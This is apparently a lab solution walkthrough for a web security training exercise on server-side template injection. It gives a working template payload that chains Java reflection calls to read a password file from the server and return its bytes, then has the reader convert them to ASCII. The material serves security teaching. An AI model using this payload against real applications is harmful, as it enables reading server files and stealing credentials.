1. Log in and edit one of the product description templates. Notice that you have access to the `product` object.
2. Load the JavaDoc for the `Object` class to find methods that should be available on all objects. Confirm that you can execute `${object.getClass()}` using the `product` object.
3. Explore the documentation to find a sequence of method invocations that grant access to a class with a static method that lets you read a file, such as:
    
    `${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}`
4. Enter this payload in one of the templates and save. The output will contain the contents of the file as decimal ASCII code points.
5. Convert the returned bytes to ASCII.
6. Click the "Submit solution" button and submit this string to solve the lab.